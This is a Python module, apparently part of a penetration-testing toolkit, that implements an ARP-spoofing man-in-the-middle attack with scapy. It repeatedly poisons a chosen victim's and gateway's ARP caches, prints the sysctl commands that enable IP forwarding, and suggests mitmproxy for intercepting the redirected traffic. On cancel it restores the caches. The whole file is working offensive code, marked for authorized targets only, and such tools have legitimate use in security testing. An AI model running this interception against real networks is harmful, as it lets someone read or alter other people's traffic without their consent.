"""mitm — ARP-spoof interception between a target and the gateway (scapy).

Poisons the target's and gateway's ARP caches so traffic flows through this
host, then (optionally) reminds you to enable IP forwarding and point a proxy
(mitmproxy) at the redirected traffic. On stop/cancel it restores both caches.

Authorized targets only. Needs root.
"""
from __future__ import annotations

import asyncio
from typing import AsyncIterator

from ..base import NetTool, run_blocking
from ..models import Category, Danger, Event, Param, ParamType, ToolSpec


class Mitm(NetTool):
    spec = ToolSpec(
        id="mitm",
        name="MITM (ARP spoof)",
        category=Category.MITM,
        danger=Danger.OFFENSIVE,
        summary="Intercept a target's traffic via ARP cache poisoning; restores on stop.",
        doc="""
        Poisons the ARP caches of a target and its gateway so their traffic flows
        through this host — the basis for interception. Enable IP forwarding (the
        tool prints the exact sysctl) so you relay rather than drop traffic, then
        point a transparent proxy (mitmproxy) at the flow, or run `capture` /
        `dnsspoof` alongside it. Cancelling the job restores both ARP caches. Needs
        root, works only on your local L2 segment, and is for authorized targets only.
        """,
        requires=["scapy"],
        needs_root=True,
        params=[
            Param("target", required=True, help="Victim host IP.",
                  placeholder="192.168.1.50"),
            Param("gateway", required=True, help="Gateway/router IP.",
                  placeholder="192.168.1.1"),
            Param("interval", ParamType.INT, default=2,
                  help="Seconds between re-poisoning rounds."),
        ],
    )

    async def run(self, **params) -> AsyncIterator[Event]:
        p = self._coerce(params)
        target, gw = p["target"], p["gateway"]
        if not target or not gw:
            yield Event.error("both target and gateway are required")
            return
        try:
            from scapy.all import ARP, Ether, send, getmacbyip, srp  # type: ignore
        except ImportError:
            yield Event.error("scapy not installed — pip install scapy")
            return

        try:
            tmac = await run_blocking(getmacbyip, target)
            gmac = await run_blocking(getmacbyip, gw)
        except Exception as exc:  # noqa: BLE001
            yield Event.error(f"ARP resolution failed: {exc}")
            return
        if not tmac or not gmac:
            yield Event.error("could not resolve target/gateway MAC — are they reachable?")
            return

        yield Event.line(f"; target {target} is-at {tmac}")
        yield Event.line(f"; gateway {gw} is-at {gmac}")
        yield Event.line("; enable forwarding so you relay, not drop, traffic:")
        yield Event.line(";   linux : sysctl -w net.ipv4.ip_forward=1")
        yield Event.line(";   macOS : sysctl -w net.inet.ip.forwarding=1")
        yield Event.line("; then point a proxy at the flow, e.g.:  mitmproxy --mode transparent")
        yield Event.status("poisoning — cancel the job to stop and restore")

        def poison() -> None:
            # Tell target we are the gateway, and the gateway we are the target.
            send(ARP(op=2, pdst=target, hwdst=tmac, psrc=gw), verbose=0)
            send(ARP(op=2, pdst=gw, hwdst=gmac, psrc=target), verbose=0)

        def restore() -> None:
            # Send correct mappings a few times to heal the caches.
            send(ARP(op=2, pdst=target, hwdst=tmac, psrc=gw, hwsrc=gmac), count=4, verbose=0)
            send(ARP(op=2, pdst=gw, hwdst=gmac, psrc=target, hwsrc=tmac), count=4, verbose=0)

        rounds = 0
        try:
            while True:
                try:
                    await run_blocking(poison)
                except PermissionError:
                    yield Event.error("permission denied — ARP injection needs root (sudo)")
                    return
                rounds += 1
                if rounds % 5 == 0:
                    yield Event.line(f"[{rounds}] re-poisoned {target} <-> {gw}")
                await asyncio.sleep(max(1, p["interval"]))
        except asyncio.CancelledError:
            yield Event.line("; restoring ARP caches…")
            try:
                await run_blocking(restore)
            except Exception:  # noqa: BLE001 — best effort on teardown
                pass
            yield Event.status("restored")
            raise
